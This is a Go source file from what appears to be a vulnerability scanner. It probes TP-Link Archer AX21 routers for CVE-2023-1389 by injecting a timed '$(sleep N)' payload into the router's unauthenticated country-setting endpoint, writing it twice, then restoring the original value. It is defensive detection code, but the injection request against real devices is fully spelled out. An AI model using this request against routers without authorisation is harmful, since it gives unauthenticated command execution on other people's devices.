package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(TPLink{}) }

const (
	ruleTPLinkCountry = "app.tplink.cve-2023-1389"
	tplinkCountry     = "/cgi-bin/luci/;stok=/locale"
)

// TPLink checks TP-Link's Archer AX21 (AX1800) for CVE-2023-1389: the page
// that sets the router's country, which asks for no sign-in, puts it in a
// shell command. A country is stored, and the command run with the one
// stored before, so the probe sends each twice: a sleep, timed. The country
// read at first is stored again at the end. Validated on the AX21 v1.20's
// 200518 and 230426 (fixed: writing it isn't possible without signing in) in
// test/labs/firmware.
type TPLink struct{}

func (TPLink) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tplink",
		Name: "TP-Link Archer AX21 command injection (CVE-2023-1389)",
		Description: "On TP-Link routers, sets the router's country, with no sign-in, to one with a sleep in it, timed: the " +
			"answer delayed as asked is the finding. Nothing but sleep runs, and the country is set back after.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "tplink", "device", "cmdi", "rce"},
		Rules:         []string{ruleTPLinkCountry},
	}
}

func (TPLink) Run(ctx context.Context, env *engine.Env) error {
	found := false
	for _, ex := range pages(env) {
		found = found || bytes.Contains(ex.Body, []byte("URL=/webpages/")) || bytes.Contains(ex.Body, []byte("/webpages/login.html"))
	}
	if !found {
		return nil
	}
	// The payload is sent as written: the server doesn't decode a "+".
	request := func(ctx context.Context, args string) (*http.Request, error) {
		return rawRequest(ctx, env, http.MethodGet, tplinkCountry+"?form=country&operation="+args, "")
	}
	req, err := request(ctx, "read")
	if err != nil {
		return err
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return err
	}
	before, ok := tplinkCountryOf(ex.Body)
	if !ok {
		return nil
	}
	country := func(secs int) string { return "$(sleep " + strconv.Itoa(secs) + ")" }
	args := func(secs int) string { return "write&country=" + url.PathEscape(country(secs)) }
	// With no country set, the first one stored isn't used by the next.
	if req, err = request(ctx, args(0)); err != nil {
		return err
	}
	if ex, err = env.HTTP.Do(req); err != nil || bytes.Contains(ex.Body, []byte("no such callback")) {
		return err // nothing was written
	}
	res, slow := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		first, err := request(ctx, args(secs))
		if err != nil {
			return nil, err
		}
		if _, err := env.HTTP.Do(first); err != nil {
			return nil, err
		}
		return request(ctx, args(secs))
	})
	// Even when the scan is out of time.
	if req, err := request(context.WithoutCancel(ctx), "write&country="+url.PathEscape(before)); err == nil {
		_, _ = env.HTTP.Do(req)
	}
	if res == nil {
		return nil
	}
	emitSlept(env, ruleTPLinkCountry, "the router's country, sent twice", country(res.Seconds),
		finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: tplinkCountry, RawQuery: "form=country"}).String(),
			Method: http.MethodGet, Parameter: "country", ParameterIn: "query"}, res, slow, nil)
	return nil
}

// tplinkCountryOf reads the country from the page's answer: {"data": {"country":
// "US"}}, or "" when none is set.
func tplinkCountryOf(body []byte) (string, bool) {
	var answer struct {
		Data json.RawMessage `json:"data"`
	}
	if json.Unmarshal(body, &answer) != nil || len(answer.Data) == 0 {
		return "", false
	}
	var set struct {
		Country *string `json:"country"`
	}
	if json.Unmarshal(answer.Data, &set) == nil && set.Country != nil {
		return *set.Country, true
	}
	return "", string(answer.Data) == `""`
}
